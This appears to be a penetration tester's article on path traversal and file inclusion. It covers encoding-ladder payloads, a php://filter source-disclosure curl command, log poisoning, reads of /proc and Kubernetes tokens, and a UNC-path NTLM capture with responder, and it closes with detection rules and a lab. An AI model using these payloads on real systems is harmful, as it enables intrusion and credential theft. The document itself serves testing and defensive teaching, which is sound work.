# LFI, RFI and path traversal: an unauthenticated seat at the filesystem, and the read that ends the engagement

Path traversal is the oldest class on my list and it still pays, because file-handling code sits below the framework's defense layer and keeps being written by hand: download endpoints, invoice generators, importers, template loaders, log viewers, export features. The craft was never the payload -- `../` has not changed in twenty-five years -- it is recognizing the sink through its disguise, confirming with one variant per request, and choosing the escalation that matches the estate. My thesis after a decade: a traversal that "only reads" is never only a read -- the filesystem is where every secret eventually rests, the attacker chooses enumeration order, and the defender gets no signal enumeration is happening at all.

The framework I use to prioritize what to read first is credential gravity. A traversal read is not worth what the file contains; it is worth what the credential in it opens next. That ordering turns "what do I read now?" into a rule: always pull one level deeper in gravity, and stop when the next credential opens nothing new.

## Recognizing the sink through its disguise

Traversable parameters rarely announce themselves: values shaped like filenames (`?file=invoice_2024.pdf`, `?lang=en`, `?tpl=header`), download endpoints answering with `Content-Disposition: attachment`, error strings echoing a path, parameters that change the response's format but not its structure. Confirm with a harmless unambiguous read -- `../../../../etc/passwd` on Linux, `..\..\windows\win.ini` on Windows -- varying depth, because you rarely know how deep the web root sits. When normalization appears to eat your dots, try an absolute path with no traversal at all (`/etc/passwd`), because some implementations strip leading `../` but pass absolute paths straight through. The encoding ladder is stack-specific: double URL-encoding (`%252e%252e%252f`) where the app decodes twice, `%c0%ae` overlong UTF-8 on legacy Java, `....//` against replace-once filters, and null bytes only on genuinely old PHP (pre-5.3.4) -- I still test once per legacy estate, having been surprised twice. One variant per request with notes keeps it defensible: when one lands, you know which mechanism won and can reproduce it.

The arithmetic: a typical estate surfaces 5-15 candidate parameters, the ladder is twelve variants deep, so 60 to 180 requests rule the class in or out -- inside the first two hours of any engagement. Operators who skip the ladder because "the framework would block it" are betting the assessment on a framework assumption the hand-written download endpoint already violated.

## Where decisions happen

The first fork comes at the confirmed read: `/etc/passwd` rendering in the response. The tempting option is to chase the flashy escalation immediately -- log poisoning, phar deserialization, whatever the cheat sheet lists as RCE. Wrong turn, and the reason is evidence sequencing: those are write-path techniques with unverified prerequisites, and attempting them burns requests before you know whether the read supports them. The right move is the gravity map: two or three surgical reads -- `php://filter` source disclosure, the environment, the config directory -- because source disclosure hands you credentials that moot every escalation discussion.

The second fork: source disclosure works and the config reveals an internal API key. The tempting option is to use the key immediately against the internal API from your test workstation. Wrong turn, and this one has legal weight: the key is usually scoped to internal networks your workstation cannot reach, and the request you are imagining is either a network violation or an out-of-scope pivot. The right move is documenting the key, its scope from the source code that uses it, and the exposure chain -- then letting the client decide whether an in-scope demonstration of the downstream access is authorized. The finding already stands at High on the disclosure alone; the pivot is the client's risk to authorize, not yours to assume.

The third fork is the /proc decision on containerized estates. You can read `/var/run/secrets/kubernetes.io/serviceaccount/token`. The tempting option is to use the token against the Kubernetes API immediately -- `kubectl --token ... auth can-i --list` is read-only and irresistible. Wrong turn when the engagement scope covers the web application and not the cluster: the API call originates from your workstation, outside the pod network, and most clusters will either reject it (which proves nothing about the pod's actual privilege) or accept it (which means the token was exfiltrated across a scope boundary you just crossed).

## PHP wrappers: the escalation nobody budgets for

On PHP the read converts to source disclosure through the filter wrapper: `php://filter/convert.base64-encode/resource=index.php` returns the source base64-encoded, sidestepping execution of the included file. Source disclosure is where the real findings live: database credentials, third-party API keys, hardcoded secrets, logic flaws invisible from outside. The filter-chain technique goes further: stacked conversion filters produce a desired byte prefix, making `php://filter` RCE reachable from a plain read on modern PHP, no `allow_url_include` required. The wrapper inventory is a capability inventory: `data://` payloads where `allow_url_include=On`, `phar://` metadata deserialization before PHP 8.0 on any filesystem function touching attacker-supplied archives, `zip://` for archives the app already accepts. Wrapper support is configuration- and version-dependent, so test the matrix against the target's actual PHP version instead of assuming from the cheat sheet.

```
# source disclosure in one request
curl -s "https://target/download.php?file=php://filter/convert.base64-encode/resource=index.php" | base64 -d
```

## Log poisoning and the /proc shortcut

The classic walk from read to execution writes attacker content into a file the server later includes: access logs with a poisoned `User-Agent`, session files under `/var/lib/php/sessions/`, mail spools, temp files, uploaded files whose storage path the traversal reaches. Each has prerequisites -- readable log, files session handler, dynamic include -- each verified with a read before any write. The modern variant needs no write: on containerized estates `/proc/self/environ`, `/proc/self/cmdline`, and `/proc/self/mounts` deliver environment, command lines, and secrets volume locations through pure reads, and `/proc/<pid>/environ` walks every process on the host. In Kubernetes the service-account token sits on a known path in every container that mounts it. I have converted more plain reads into Critical findings through `/proc` than through any write primitive; it leaves no application-log trace -- the reads look like normal requests to the endpoint that served the last download.

## Noise pricing

Traversal testing has an odd noise profile: the HTTP layer is loud in volume but anonymous in shape; the host layer is silent. A hundred probes against one download endpoint write a hundred access-log lines with anomalous paths -- visible to anyone who greps, flagged by WAF rules in the OWASP CRS 930100/930120 families if a WAF sits in front. The host layer sees nothing: file reads through the application's own user generate no audit events unless auditd was deliberately pointed at sensitive paths, which almost nobody does. The accounting that matters is what you touch, not what you send. My standing rules: log poisoning only on engagements where the client agreed to temporary artifact injection in the rules of engagement, and every planted artifact logged in the report with a removal note. The canary discipline: one UNC attempt, one unique hostname, so the client's own logs reconcile with mine line for line.

## Failure modes and how they lie to you

The first failure is the filter that looks like protection. Your `../` sequences return the same page unchanged and you mark the parameter safe -- but the application is prepending its own base directory and the filter is stripping your dots, while an absolute path (`/etc/passwd`) sails through untouched. How you notice: the response for the absolute-path probe differs in byte count even when the traversal probes do not. Wrong recovery is deeper encoding stacks against a filter that is not the obstacle. Right recovery is separating the two questions -- does the sink accept absolute paths, and does it accept traversal -- because implementations block exactly one and developers rarely block both.

The second failure is the read that returns 200 with garbage. You confirm `/etc/passwd` on the first estate and then apply the same expectation everywhere -- but the sink is a Java service that base64s its responses, or a PDF generator that embeds your file inside a rendered document, or an image resizer that rejects non-image magic bytes. How you notice: a 200 whose body is not what you sent the path for. Wrong recovery is assuming the sink is dead. Right recovery is checking the response envelope: traversal through binary-processing sinks is one of the most under-tested variants in the class, and the file content is usually there -- inside the PDF, inside the ZIP, past the magic-byte check that a GIF header prefix defeats.

The third failure is the null-byte legacy reflex in reverse. An operator tests null bytes only on "old" stacks and skips them on anything modern -- right call -- but then also skips the overlong UTF-8 and double-encoding variants on a modern Java appliance where the front proxy decodes once and the back servlet decodes again. How you notice: the front-end WAF logs a blocked traversal for the exact request the backend processed anyway. Wrong recovery is treating a WAF block as a sink block. Right recovery is always reading the backend behavior separately from the front-end verdict -- the class exists precisely because there are two parsers and they disagree.

## Windows estates and the reads that matter

```
# non-destructive NTLM-capture canary via a UNC traversal value
curl -s "https://target/download.php?file=\\\\10.10.10.9\\share\\x" --max-time 5
# responder side (your own infra, in-scope hosts only)
sudo responder -I eth0 -v
```

On Windows the grammar changes: backslashes, drive letters (`C:\`), and UNC paths (`\\attacker\share\x`) that fire NTLM authentication at a host you control -- which turns the traversal into a hash-capture primitive via SMB, testable non-destructively with `responder -I eth0` and a canary UNC path. The follow-on reads matter more than the first: readable `web.config` means connection strings and machineKey values; readable `C:\Windows\System32\inetsrv\config\applicationHost.config` means every IIS binding and credential; readable `C:\inetpub\logs\LogFiles\` means a record of every request anyone made, including other attackers'; readable `GroupPolicy` script paths means deployment passwords.

## What defenders get wrong, and what remains observable

The durable fix is architecture, not filtering: resolve the resource server-side against an allowlist of identifiers -- `?doc=142` never `?doc=invoice.pdf` -- reject any client-supplied path component, canonicalize before checking, and run the file-serving tier with minimum readable surface. What remains observable when the attack succeeds is the request itself, because traversal enumeration is not stealthy at the HTTP layer even when it is at the host layer:

| Signal | Telemetry | Meaning | Noise |
|---|---|---|---|
| Encoded traversal in URI | IIS `cs-uri-query`, Apache `%{REQUEST_URI}` | automated or manual traversal | medium (scanners) |
| php://filter in parameter | WAF rule (OWASP CRS 930120/930100) | source-disclosure attempt | low |
| UNC path in any parameter | Sysmon Event ID 3, 445 outbound | NTLM capture via traversal | very low |
| Long uniform responses from one endpoint | IIS sc-status 200 + anomalous sc-bytes | successful file reads, no errors | low |
| /proc reads from a web process | auditd openat on procfs, path contains environ | container credential theft | very low |
| Traversal followed by auth from new IP | 4624 after 400/500 burst | read-to-credential pivot | low |

The durable server-side telemetry for the read itself is syscall-level: an `auditd` rule such as `-a always,exit -F arch=b64 -S openat -F path=/etc/shadow -F success=1` catches the read no matter how the web layer encoded it. Every traversal I have found in the last five years was in hand-written file handling; the frameworks solved this class, and the custom code never got the memo.

A scoping lesson: on a two-week engagement I found the sink on day one in a branded PDF-export feature the client called "harmless internal tooling", and the read chain (`web.config` -> internal API credentials -> domain foothold) consumed more billable hours than the entire external perimeter combined. The client's own threat model had ranked the endpoint as Informational because no security scanner ever flagged it -- the disguise is the point.**A traversal is not a file-read bug -- it is an unauthenticated seat at the server's filesystem, and the file you read first should always be the one that ends the engagement.**

## The honest counterargument: containerized read-only everything, honestly

The strongest version of this defense: read-only rootless containers with immutable filesystems, secrets as mounted volumes with `subPath` and `defaultMode 0400` rather than environment variables, audience-bound short-TTL service-account tokens, deny-by-default egress, and a distroless web tier with no shell, no on-disk logs, no config files. One estate I tested was built that way, and the classic file-read chain -- log poisoning, session files, environ -- was structurally dead: nothing on the filesystem to poison, credentials bound to the pod's own identity. The bypass evolution shifted gravity rather than force: when the local filesystem holds nothing, the interesting reads are the mounted ones -- projected tokens, API-key volumes, and the cloud metadata endpoint reachable through the same SSRF-shaped sink. Its strength created the target list: everything a pod can read is by definition what its compromise exposes, so the hardening question becomes which mounts exist, not whether the image has a shell. Second evolution: the sink survives the platform -- a hand-written Java export feature inside a hardened pod still takes a path, and absolute-path reads of mounted secrets bypass every read-only guarantee. Where it genuinely holds: read-to-RCE classes, which immutable rootless filesystems make extinct. Where it loses: read-to-credential classes, because credentials must be readable by the process using them, and the attacker needs one file the process needs.

## The whole path once: one download request to a cloud key in seven hops

Follow one artifact: `GET /export?doc=invoice_2024.pdf` at 16:41. Hop 1: the parameter reaches a hand-written resolver concatenating the value onto a base directory; `doc=../../etc/passwd` returns the file as `application/pdf` -- the read is real but wrapped. Hop 2: the same sink with `doc=/var/run/secrets/kubernetes.io/serviceaccount/token` (absolute, no traversal) returns the projected token inside the PDF envelope. Transition: path trust to credential read. Hop 3: `doc=/var/run/secrets/kubernetes.io/serviceaccount/namespace` completes the identity pair. Hop 4: reading `/proc/self/environ` is blocked -- read-only container, no environ exposure on that kernel -- confirming the platform half of the defense works. Hop 5: the sink also accepts `doc=file:///var/run/secrets/...`, proving URI-scheme trust is a separate bug from path traversal. Hop 6: the token's JWT payload, decoded locally, shows an audience of `vault` and a TTL of ten minutes -- the strong platform's stamp, and the reason the token is worthless outside its window. Hop 7: the engagement finding stands at High on hops 2-3 alone: an unauthenticated read of the pod's identity, regardless of the TTL. Seven hops, six requests, and the defense that mattered was hop 6's audience binding -- everything else in the chain succeeded. That is the honest shape of this class in 2026: the read keeps working; the defense has moved to making the read's prize expire.

## Actor tiers on the read primitive

Script kiddie: points a public scanner's traversal module at the endpoint, gets one `/etc/passwd`, reports it, moves on -- defenders see a WAF burst and one ticket. Organized intrusion set: reads with the gravity map -- one source disclosure, one config listing, one credential file -- through the same endpoint at human pace, leaving a handful of 200s with anomalous byte counts. Advanced/resourced actor: reads the mount table first (`/proc/self/mounts`), identifies which secrets volumes exist, and pulls exactly one credential weeks before using it -- the access-log correlation window closes long before the credential fires. What each tier predicts: scanner noise, uniform-200 byte-count anomalies, then a cloud-key incident whose first forensic question -- "when was this file first read by the web tier" -- the estate cannot answer, because application-level file reads generate no host telemetry. That unanswerable question is the argument for the auditd rule in the detection section.

## Detection engineering: the silent uniform read

```yaml
title: Single Endpoint Serving Abnormally Uniform Large Responses
id: 4e9b6d18-2a7c-4f52-8b3d-9c1e5a7f0d43
status: experimental
logsource:
    category: webserver
detection:
    selection:
        sc-status: 200
        cs-uri-stem|contains: '/export'
    condition: selection | window_count(cs-uri-stem) > 20
                within 10m with sc-bytes stdev < 5%
```

Rendered practically as a Splunk or KQL aggregation over one hour of access logs: group by endpoint, flag windows where response sizes cluster tightly while the queried parameters vary widely -- the signature of a file-read oracle being walked. False-positive budget: legitimate bulk downloads -- report batches, invoice archives -- produce the same shape; I budget one triaged cluster a week on a mid-size estate, resolved by checking whether parameters are enumeration-shaped (relative paths, procfs, wrappers) or business-shaped. The shape check keeps the budget honest: business downloads vary parameters semantically, traversal enumerates them syntactically, and the difference survives base64-wrapped responses.

## What I would hunt next

Three surfaces the gravity model implies and that I keep finding untested. First, the PDF/ZIP envelope: traversal through binary-processing sinks is the most under-tested variant in the class -- probe every export feature with an absolute path whose content lands inside the rendered artifact. Second, the resolver's scheme table: Java resolvers accept `file://`, `http://`, and `jndi://` in one parameter -- a separate attack surface from path normalization, untested per-scheme everywhere I have looked. Third, the mount inventory as an attack map: list which secrets volumes are mounted where on every containerized estate -- that list is the true blast radius of any read primitive, and nobody has drawn it, including the platform team.

## Proof of concept

`v5-poc/lfi-rfi-path-traversal-poc.py` runs the encoding ladder and the gravity map against a simulated hand-written download resolver -- the sink that strips one `../` pass, prepends its base directory, and passes absolute paths through, wrapped in a PDF envelope. On the selftest it exits 0 with:

```
[BLOCKED] ../../etc/passwd -- stripped once, stays in web root
[BLOCKED] ....//....//etc/passwd -- replace-once defeated
[LANDED]  /etc/passwd -- absolute path, no traversal needed
[GRAVITY] read 1: /app/config/connections.py -- connection string
[GRAVITY] read 2: /var/run/secrets/kubernetes.io/serviceaccount/token -- projected credential
verdict: sink accepts absolute paths; gravity map ends the engagement
```

Four ladder requests name the winning mechanism; the gravity map then decides what to read first on whatever read wins.

## The lab

`v5-lab/lfi-rfi-path-traversal-lab.yml` is one deliberately vulnerable flask export service under docker reproducing exactly that resolver, plus the offline replica in the POC. Lab exercises: walk the ladder and note the mechanism per request, read the fixture secret volume by absolute path, then fix the resolver to an identifier allowlist and re-run until every variant returns 400.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.

## Where this gets hard

### Where the method runs out
Path traversal on a well-configured nginx stops being a file-read exercise and becomes an application-logic exercise: the question is which *serveable* endpoint accepts a path. Static file handlers are hardened; download features, report generators, and zip-slip-on-import are not. The senior failure is testing `/download?file=` and leaving.

### The advanced variant
Own the three escalation classes: traversal-to-RCE through log poisoning or PHP filter chains when an include sink exists, traversal-to-SSRF on cloud estates (the path handler that also accepts `file:///var/run/secrets/...`), and archive extraction attacks — zip slip on the upload side of the same feature. On Windows targets, work the short-name (8.3) and ADS variants; on .NET, test the dual-parser normalization gap between IIS and the framework.

### Related notes
Archive tricks belong to `file-upload-attack-surface`; cloud-credential reads via traversal chain into `aws-security-review-notes` and `azure-security-review-notes`.
